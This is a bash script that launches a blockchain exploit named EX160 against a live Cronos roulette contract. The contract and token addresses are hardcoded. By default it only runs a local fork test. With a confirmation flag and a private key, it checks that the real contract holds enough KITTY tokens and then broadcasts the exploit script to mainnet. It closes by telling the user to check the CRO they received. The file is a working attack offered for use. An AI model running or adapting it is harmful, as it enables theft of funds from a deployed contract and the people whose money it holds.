#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"

RPC_URL="${RPC_URL:-https://evm.cronos.org}"

if [[ "${CONFIRM_BROADCAST:-0}" != "1" ]]; then
  echo "[dry-run] Running local fork test against Cronos block 113839789; no transaction will be signed or broadcast."
  RPC_URL="$RPC_URL" forge test --match-path test/EX160ForkTest.t.sol -vv
  echo "[dry-run] PASS. To broadcast set CONFIRM_BROADCAST=1, PRIVATE_KEY and RPC_URL."
  exit 0
fi

if [[ -z "${PRIVATE_KEY:-}" ]]; then
  echo "ERROR: CONFIRM_BROADCAST=1 requires PRIVATE_KEY in env." >&2
  exit 1
fi

echo "[broadcast] Confirming live preflight before sending..."
ROULETTE=0x6d52893E273FdF990F891D732Ade3Cc197C58399
KITTY=0x4d7c922D6C12CfbF5BC85F56c9ccB1F61f49bf61
MAXBET=$(cast call $ROULETTE "maxBetToken(address)(uint256)" $KITTY --rpc-url "$RPC_URL" | awk '{print $1}')
WHITE=$(cast call $ROULETTE "whitelistedTokens(address)(bool)" $KITTY --rpc-url "$RPC_URL")
BAL=$(cast call $KITTY "balanceOf(address)(uint256)" $ROULETTE --rpc-url "$RPC_URL" | awk '{print $1}')
if [[ "$WHITE" != "true" ]] || ! python3 -c 'import sys; sys.exit(0 if (int(sys.argv[1])>=10000000000000000000000 and int(sys.argv[2])>=360000000000000000000000) else 1)' "$MAXBET" "$BAL"; then
  echo "ERROR: live Roulette state failed preflight (whitelisted=$WHITE maxBet=$MAXBET kittyBalance=$BAL)" >&2
  exit 1
fi

forge script script/EX160Exploit.s.sol:EX160ExploitScript \
  --rpc-url "$RPC_URL" --broadcast --slow -vv
echo "[broadcast] Done. Verify the returned CRO balance and Roulette KITTY balance on explorer."
